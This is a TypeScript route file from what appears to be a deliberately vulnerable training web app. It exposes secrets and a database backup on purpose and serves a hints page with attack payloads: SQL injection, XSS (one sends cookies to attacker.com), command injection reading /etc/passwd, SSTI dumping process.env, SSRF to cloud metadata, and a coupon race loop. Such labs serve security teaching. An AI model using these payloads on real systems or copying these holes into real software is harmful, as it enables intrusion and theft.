/**
 * VULNERABLE APP - MISCELLANEOUS / SECURITY MISCONFIGURATION ROUTES
 *
 * [VULN: EXPOSED-CONFIG]  Config endpoint reveals secrets, DB path, API keys (Easy)
 * [VULN: EXPOSED-BACKUP]  SQLite database file downloadable at /backup/ (Easy)
 * [VULN: VERBOSE-ERRORS]  Global error handler reveals stack traces (Easy)
 * [VULN: MISSING-HEADERS] No security headers set anywhere (Easy)
 * [VULN: HARDCODED-KEYS]  API keys in config response (Easy)
 */

import { Router, type Request, type Response } from "express";
import path from "node:path";
import fs from "node:fs";
import { HARDCODED_API_KEY, INTERNAL_SECRET } from "../db.js";
import { layout } from "../layout.js";

const router = Router();

// ─── EXPOSED CONFIGURATION ────────────────────────────────────────────────────

// [VULN: EXPOSED-CONFIG] Full app config including secrets available without auth
// [VULN: HARDCODED-KEYS] API keys embedded in config response
router.get("/config", (_req: Request, res: Response) => {
  res.json({
    warning: "VULNERABLE: This endpoint should require admin auth and never expose secrets",
    vulnerability: "EXPOSED-CONFIG + HARDCODED-KEYS + MISSING-AUTHZ",
    app: {
      name: "Employee Portal",
      version: "2.1.0",
      environment: process.env.NODE_ENV || "development",
      port: process.env.PORT || 8080,
    },
    database: {
      type: "SQLite",
      // [VULN: EXPOSED-CONFIG] DB path reveals filesystem layout
      path: path.join(process.cwd(), "vulnapp.db"),
      backup: "/backup/database.bak",
    },
    secrets: {
      // [VULN: HARDCODED-KEYS] Hardcoded API keys in config
      api_key: HARDCODED_API_KEY,
      internal_secret: INTERNAL_SECRET,
      session_secret: process.env.SESSION_SECRET || "dev-secret-key-change-in-production",
      jwt_secret: "jwt-signing-secret-hardcoded-2024",
      aws_access_key: "AKIAIOSFODNN7EXAMPLE",
      aws_secret: "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
    },
    ldap: {
      server: "ldap://internal-ldap.company.local",
      bind_dn: "cn=admin,dc=company,dc=local",
      bind_password: "LdapAdmin2024!",
    },
    smtp: {
      host: "smtp.company.internal",
      port: 587,
      user: "noreply@company.com",
      password: "SmtpPassword123",
    },
  });
});

// ─── DATABASE BACKUP ──────────────────────────────────────────────────────────

// [VULN: EXPOSED-BACKUP] Full SQLite database downloadable — contains all passwords
router.get("/backup/database.bak", (req: Request, res: Response): void => {
  const dbPath = path.join(process.cwd(), "vulnapp.db");
  if (!fs.existsSync(dbPath)) {
    res.status(404).send("Database not found. Start the app first to initialize the DB."); return;
  }
  // [VULN: EXPOSED-BACKUP] Database file (with plaintext passwords) served directly
  res.setHeader("Content-Type", "application/octet-stream");
  res.setHeader("Content-Disposition", "attachment; filename=\"database.bak\"");
  res.sendFile(dbPath);
});

// ─── DASHBOARD ────────────────────────────────────────────────────────────────

router.get("/dashboard", (req: Request, res: Response) => {
  const session = req.session as any;
  if (!session.userId) return res.redirect("/?msg=Please+login+first");
  const user = { id: session.userId, username: session.username, role: session.role };

  res.send(layout("Dashboard", `
    <div class="d-flex justify-content-between mb-4">
      <div>
        <h2>Welcome, <strong>${session.username}</strong>!</h2>
        <p class="text-muted">Role: <span class="badge bg-${session.role === "admin" ? "danger" : "secondary"}">${session.role}</span>
        &nbsp; <a href="/profile" class="small">View Profile</a></p>
      </div>
      <div class="text-end">
        <span class="badge bg-danger">OWASP Vulnerable Lab</span>
      </div>
    </div>

    <div class="row g-3 mb-4">
      <div class="col-md-4">
        <a href="/employees" class="card text-decoration-none text-dark h-100">
          <div class="card-body text-center py-4">
            <i class="bi bi-people-fill fs-1 text-primary"></i>
            <h5 class="mt-2">Employees</h5>
            <p class="text-muted small">Browse directory (no auth check)</p>
            <span class="badge bg-warning text-dark">VULN: MISSING-AUTHZ</span>
          </div>
        </a>
      </div>
      <div class="col-md-4">
        <a href="/search?q=" class="card text-decoration-none text-dark h-100">
          <div class="card-body text-center py-4">
            <i class="bi bi-search fs-1 text-success"></i>
            <h5 class="mt-2">Search</h5>
            <p class="text-muted small">SQL injection &amp; reflected XSS</p>
            <span class="badge bg-danger">VULN: SQLI + XSS</span>
          </div>
        </a>
      </div>
      <div class="col-md-4">
        <a href="/messages" class="card text-decoration-none text-dark h-100">
          <div class="card-body text-center py-4">
            <i class="bi bi-envelope-fill fs-1 text-info"></i>
            <h5 class="mt-2">Messages</h5>
            <p class="text-muted small">Stored XSS in inbox</p>
            <span class="badge bg-danger">VULN: XSS-STORED</span>
          </div>
        </a>
      </div>
      <div class="col-md-4">
        <a href="/upload" class="card text-decoration-none text-dark h-100">
          <div class="card-body text-center py-4">
            <i class="bi bi-cloud-upload-fill fs-1 text-warning"></i>
            <h5 class="mt-2">File Upload</h5>
            <p class="text-muted small">Unrestricted file upload</p>
            <span class="badge bg-danger">VULN: UPLOAD</span>
          </div>
        </a>
      </div>
      <div class="col-md-4">
        <a href="/diagnostics" class="card text-decoration-none text-dark h-100">
          <div class="card-body text-center py-4">
            <i class="bi bi-terminal-fill fs-1 text-danger"></i>
            <h5 class="mt-2">Diagnostics</h5>
            <p class="text-muted small">Command injection, SSTI, SSRF</p>
            <span class="badge bg-danger">VULN: CMDI + SSTI + SSRF</span>
          </div>
        </a>
      </div>
      <div class="col-md-4">
        <a href="/admin" class="card text-decoration-none text-dark h-100">
          <div class="card-body text-center py-4">
            <i class="bi bi-shield-lock-fill fs-1 text-secondary"></i>
            <h5 class="mt-2">Admin Panel</h5>
            <p class="text-muted small">Forced browsing, privilege escalation</p>
            <span class="badge bg-warning text-dark">VULN: AUTHZ</span>
          </div>
        </a>
      </div>
    </div>

    <div class="card border-danger">
      <div class="card-header bg-danger text-white"><strong>Quick Vulnerability Reference</strong></div>
      <div class="card-body">
        <div class="row">
          <div class="col-md-6">
            <ul class="small mb-0">
              <li><strong>SQLi (login):</strong> <code>' OR '1'='1' --</code> in username field</li>
              <li><strong>SQLi (search):</strong> <code>' UNION SELECT 1,username,password,email,role,salary,null,null FROM users --</code></li>
              <li><strong>XSS (reflected):</strong> <code>/search?q=&lt;script&gt;alert(1)&lt;/script&gt;</code></li>
              <li><strong>XSS (DOM):</strong> <code>/#&lt;img src=x onerror=alert(document.cookie)&gt;</code></li>
              <li><strong>XSS (stored):</strong> Login as john.doe/password123, check messages</li>
              <li><strong>IDOR:</strong> <code>/employees/1</code> (admin profile) as any user</li>
            </ul>
          </div>
          <div class="col-md-6">
            <ul class="small mb-0">
              <li><strong>Forced browse:</strong> <code>/admin?admin=true</code></li>
              <li><strong>Priv-esc:</strong> <code>POST /admin/users/YOUR_ID/role</code> with role=admin</li>
              <li><strong>CMDI:</strong> Diagnostics ping: <code>127.0.0.1; id</code></li>
              <li><strong>SSRF:</strong> Fetch: <code>http://localhost:8080/api/debug/users</code></li>
              <li><strong>SSTI:</strong> Template: <code>{{constructor.constructor('return process.env')()}}</code></li>
              <li><strong>Config dump:</strong> <a href="/config">/config</a> | <a href="/backup/database.bak">DB Backup</a></li>
            </ul>
          </div>
        </div>
      </div>
    </div>

    <!-- [VULN: HTML-COMMENTS] Developer notes with sensitive info -->
    <!-- TODO: Remove debug endpoints before production
         Admin backdoor: GET /admin?admin=true
         DB at: /backup/database.bak
         All passwords are plaintext in users table
         Session secret: check /config
    -->
  `, user));
});

// ─── HINTS PAGE ───────────────────────────────────────────────────────────────

router.get("/hints", (req: Request, res: Response) => {
  const session = req.session as any;
  const user = session.userId
    ? { id: session.userId, username: session.username, role: session.role }
    : null;

  const hints = [
    { id: "A01", level: "Easy", title: "Broken Access Control", vuln: "IDOR / MISSING-AUTHZ",
      desc: "Access any employee profile at /employees/:id without an ownership check. Try accessing /employees/1 as a regular user.",
      hint: "Use sequential IDs to enumerate all employee records. Check if /admin/users is accessible without admin privileges.",
      tool: "Browser / Burp Suite", owasp: "WSTG-ATHZ-01" },
    { id: "A02", level: "Easy", title: "SQL Injection - Login", vuln: "SQLI-LOGIN",
      desc: "The login form concatenates username and password into a raw SQL query.",
      hint: "Try: username = `admin'--` to bypass password. Or `' OR '1'='1' --` to login as the first user.",
      tool: "Browser / sqlmap", owasp: "WSTG-INPV-05" },
    { id: "A03", level: "Easy", title: "SQL Injection - Search", vuln: "SQLI-SEARCH",
      desc: "The search field at /search uses raw string concatenation in the SQL WHERE clause.",
      hint: "Try: `' OR '1'='1` to dump all records. Try UNION attack: `' UNION SELECT 1,username,password,email,role,salary,null,null FROM users --`",
      tool: "Browser / sqlmap", owasp: "WSTG-INPV-05" },
    { id: "A04", level: "Easy", title: "Reflected XSS", vuln: "XSS-REFLECTED",
      desc: "The search term is reflected back into the page via innerHTML without sanitization.",
      hint: "Try: `/search?q=<img src=x onerror=alert(document.cookie)>` — the payload executes in the search-term display.",
      tool: "Browser", owasp: "WSTG-INPV-01" },
    { id: "A05", level: "Easy", title: "DOM-based XSS", vuln: "XSS-DOM",
      desc: "The URL fragment (#hash) is inserted into the page using innerHTML.",
      hint: "Navigate to: `/#<img src=x onerror=alert(1)>` — the hash is decoded and injected.",
      tool: "Browser", owasp: "WSTG-INPV-01" },
    { id: "A06", level: "Medium", title: "Stored XSS", vuln: "XSS-STORED",
      desc: "Messages are stored and displayed without sanitization. Login as john.doe to see the pre-seeded payload.",
      hint: "Login as john.doe/password123 and visit /messages. Send a message with: `<script>fetch('http://attacker.com?c='+document.cookie)</script>`",
      tool: "Browser", owasp: "WSTG-INPV-02" },
    { id: "A07", level: "Medium", title: "Session Fixation", vuln: "SESSION-FIXATION",
      desc: "Session ID is not regenerated after login — attacker can set a known session ID before victim logs in.",
      hint: "Set a cookie `connect.sid=known_value` before logging in. After login, check if the session ID changed.",
      tool: "Burp Suite / Browser DevTools", owasp: "WSTG-SESS-03" },
    { id: "A08", level: "Easy", title: "User Enumeration", vuln: "USER-ENUM",
      desc: "Different error messages distinguish between 'no such user' and 'wrong password'.",
      hint: "Try logging in with a non-existent username vs a valid username with the wrong password. Compare the error messages.",
      tool: "Browser / Burp Suite Intruder", owasp: "WSTG-ATHN-04" },
    { id: "A09", level: "Medium", title: "Weak Password Reset", vuln: "WEAK-RESET",
      desc: "Reset tokens are predictable: base64(userId + ':reset-salt-2024'). Anyone who knows a user ID can generate their token.",
      hint: "Visit /password-reset and use User ID 1 (admin). The token shown is base64('1:reset-salt-2024'). Generate it offline: `btoa('2:reset-salt-2024')` for user 2.",
      tool: "Browser / Python", owasp: "WSTG-ATHN-09" },
    { id: "A10", level: "Medium", title: "Privilege Escalation", vuln: "PRIV-ESC + PARAM-TAMPER",
      desc: "Role is updated directly from POST body. Any logged-in user can send POST /admin/users/:id/role with role=admin.",
      hint: "While logged in as a regular user, POST to /admin/users/YOUR_USER_ID/role with body `role=admin`. Then refresh — your navbar will show Admin.",
      tool: "Burp Suite / curl", owasp: "WSTG-ATHZ-02" },
    { id: "A11", level: "Hard", title: "Command Injection", vuln: "CMDI",
      desc: "The ping tool at /diagnostics concatenates user input into a shell exec() call.",
      hint: "Try host: `127.0.0.1; id` or `127.0.0.1 && cat /etc/passwd` or `$(whoami)`.",
      tool: "Browser / Burp Suite", owasp: "WSTG-INPV-12" },
    { id: "A12", level: "Hard", title: "Server-Side Template Injection", vuln: "SSTI",
      desc: "The template engine at /diagnostics uses `new Function()` to evaluate template expressions.",
      hint: "Try: `{{constructor.constructor('return process.env')()}}` or `{{constructor.constructor('return process.version')()}}`",
      tool: "Browser / Burp Suite", owasp: "WSTG-INPV-18" },
    { id: "A13", level: "Hard", title: "SSRF", vuln: "SSRF",
      desc: "The URL fetch tool at /diagnostics sends server-side requests to any URL.",
      hint: "Try: `http://localhost:8080/api/debug/users` (internal API), `http://localhost:8080/config` (secrets), or `http://169.254.169.254/` (AWS metadata).",
      tool: "Browser / Burp Suite", owasp: "WSTG-INPV-19" },
    { id: "A14", level: "Easy", title: "Exposed Configuration", vuln: "EXPOSED-CONFIG",
      desc: "GET /config returns the full app config including API keys, passwords, and session secret — with no authentication.",
      hint: "Visit /config directly. Also check /backup/database.bak to download the full SQLite database with plaintext passwords.",
      tool: "Browser / curl", owasp: "WSTG-CONF-05" },
    { id: "A15", level: "Easy", title: "Plaintext Passwords", vuln: "PLAINTEXT-PASSWORDS",
      desc: "All passwords stored and compared as plaintext. Use admin/admin123, test/test, john.doe/password123.",
      hint: "Download /backup/database.bak, open with DB Browser for SQLite, query: SELECT username, password FROM users.",
      tool: "DB Browser for SQLite", owasp: "WSTG-CRYP-04" },
    { id: "A16", level: "Easy", title: "Directory Listing", vuln: "DIR-LISTING",
      desc: "The /uploads/ endpoint lists all uploaded files with no authentication.",
      hint: "Navigate to /uploads/ — all uploaded files are listed and downloadable, including any web shells uploaded.",
      tool: "Browser", owasp: "WSTG-CONF-04" },
    { id: "A17", level: "Easy", title: "Price Manipulation", vuln: "PRICE-MANIP",
      desc: "Product prices come from a hidden HTML form field — change it before submitting.",
      hint: "Go to /shop, open DevTools, find the hidden `price` input, change it to `0.01`, submit the form.",
      tool: "Browser DevTools / Burp Suite", owasp: "WSTG-BUSL-08" },
    { id: "A18", level: "Medium", title: "Coupon Abuse", vuln: "COUPON-ABUSE",
      desc: "Coupon check and increment are non-atomic — concurrent requests can reuse a coupon multiple times.",
      hint: "Send many concurrent requests to POST /shop/coupon with code=SAVE10. Use: `for i in {1..20}; do curl -s -b 'your-cookie' -d 'code=SAVE10&amount=100' /shop/coupon & done`",
      tool: "curl / Burp Intruder", owasp: "WSTG-BUSL-09" },
    { id: "A19", level: "Medium", title: "Missing CSRF Protection", vuln: "CSRF",
      desc: "No CSRF tokens on any form — any site can make authenticated requests on behalf of a logged-in user.",
      hint: "Create an HTML page with a form POSTing to /shop/buy with modified price. If a logged-in user visits your page, the purchase happens silently.",
      tool: "Browser / Burp Suite", owasp: "WSTG-SESS-05" },
    { id: "A20", level: "Medium", title: "Sensitive Data in Comments", vuln: "HTML-COMMENTS",
      desc: "HTML source contains admin credentials, internal paths, and API keys in comments.",
      hint: "View source on any page (Ctrl+U). Search for <!-- to find embedded credentials and path disclosures.",
      tool: "Browser (View Source)", owasp: "WSTG-INFO-05" },
  ];

  const hintCards = hints.map(h => {
    const levelColor = h.level === "Easy" ? "success" : h.level === "Medium" ? "warning" : "danger";
    return `
    <div class="col-md-6 mb-3">
      <div class="card h-100 border-${levelColor}">
        <div class="card-header d-flex justify-content-between bg-${levelColor} ${levelColor === "warning" ? "text-dark" : "text-white"}">
          <span><strong>${h.id}</strong> ${h.title}</span>
          <span class="badge bg-light text-dark">${h.level}</span>
        </div>
        <div class="card-body">
          <p class="small text-muted mb-1"><strong>Vuln:</strong> ${h.vuln} &nbsp;|&nbsp; <strong>OWASP:</strong> ${h.owasp}</p>
          <p class="small mb-2">${h.desc}</p>
          <details>
            <summary class="small text-primary" style="cursor:pointer">Show Hint</summary>
            <p class="small mt-2 p-2 bg-light rounded">${h.hint}</p>
            <p class="small text-muted mb-0"><strong>Tool:</strong> ${h.tool}</p>
          </details>
        </div>
      </div>
    </div>
    `;
  }).join("");

  res.send(layout("Security Hints", `
    <div class="d-flex justify-content-between mb-3">
      <h2><i class="bi bi-question-circle-fill text-info"></i> Security Testing Hints</h2>
      <div>
        <span class="badge bg-success me-1">Easy</span>
        <span class="badge bg-warning text-dark me-1">Medium</span>
        <span class="badge bg-danger">Hard</span>
      </div>
    </div>
    <p class="text-muted">Expand each card for a hint. Try to find the vulnerabilities before looking.</p>

    <div class="card mb-4 border-info">
      <div class="card-header bg-info text-white"><strong>Test Accounts</strong></div>
      <div class="card-body">
        <table class="table table-sm mb-0">
          <thead><tr><th>Username</th><th>Password</th><th>Role</th><th>Notes</th></tr></thead>
          <tbody>
            <tr class="table-danger"><td>admin</td><td>admin123</td><td>admin</td><td>Default admin — change immediately in real apps</td></tr>
            <tr><td>john.doe</td><td>password123</td><td>user</td><td>Has XSS payload in inbox</td></tr>
            <tr><td>jane.smith</td><td>qwerty</td><td>user</td><td>HR user</td></tr>
            <tr><td>bob.jones</td><td>test</td><td>user</td><td>Finance user</td></tr>
            <tr><td>test</td><td>test</td><td>user</td><td>Minimal test account</td></tr>
          </tbody>
        </table>
      </div>
    </div>

    <div class="row">${hintCards}</div>

    <div class="card mt-3 border-dark">
      <div class="card-header bg-dark text-white"><strong>Quick Reference: Key URLs</strong></div>
      <div class="card-body">
        <div class="row">
          <div class="col-md-6">
            <ul class="small mb-0">
              <li><code>GET /</code> — Login (SQLi)</li>
              <li><code>GET /register</code> — Registration (param tamper)</li>
              <li><code>GET /employees/:id</code> — IDOR</li>
              <li><code>GET /search?q=</code> — SQLi + XSS</li>
              <li><code>GET /admin</code> — Forced browse</li>
              <li><code>GET /admin/users</code> — No admin check</li>
              <li><code>GET /messages?user=admin</code> — IDOR inbox</li>
            </ul>
          </div>
          <div class="col-md-6">
            <ul class="small mb-0">
              <li><code>GET /config</code> — Exposed secrets</li>
              <li><code>GET /backup/database.bak</code> — DB download</li>
              <li><code>GET /uploads/</code> — Dir listing</li>
              <li><code>GET /api/debug/users</code> — Auth-free user dump</li>
              <li><code>POST /diagnostics/ping</code> — Command injection</li>
              <li><code>POST /diagnostics/template</code> — SSTI</li>
              <li><code>POST /diagnostics/fetch</code> — SSRF</li>
            </ul>
          </div>
        </div>
      </div>
    </div>
  `, user));
});

export default router;
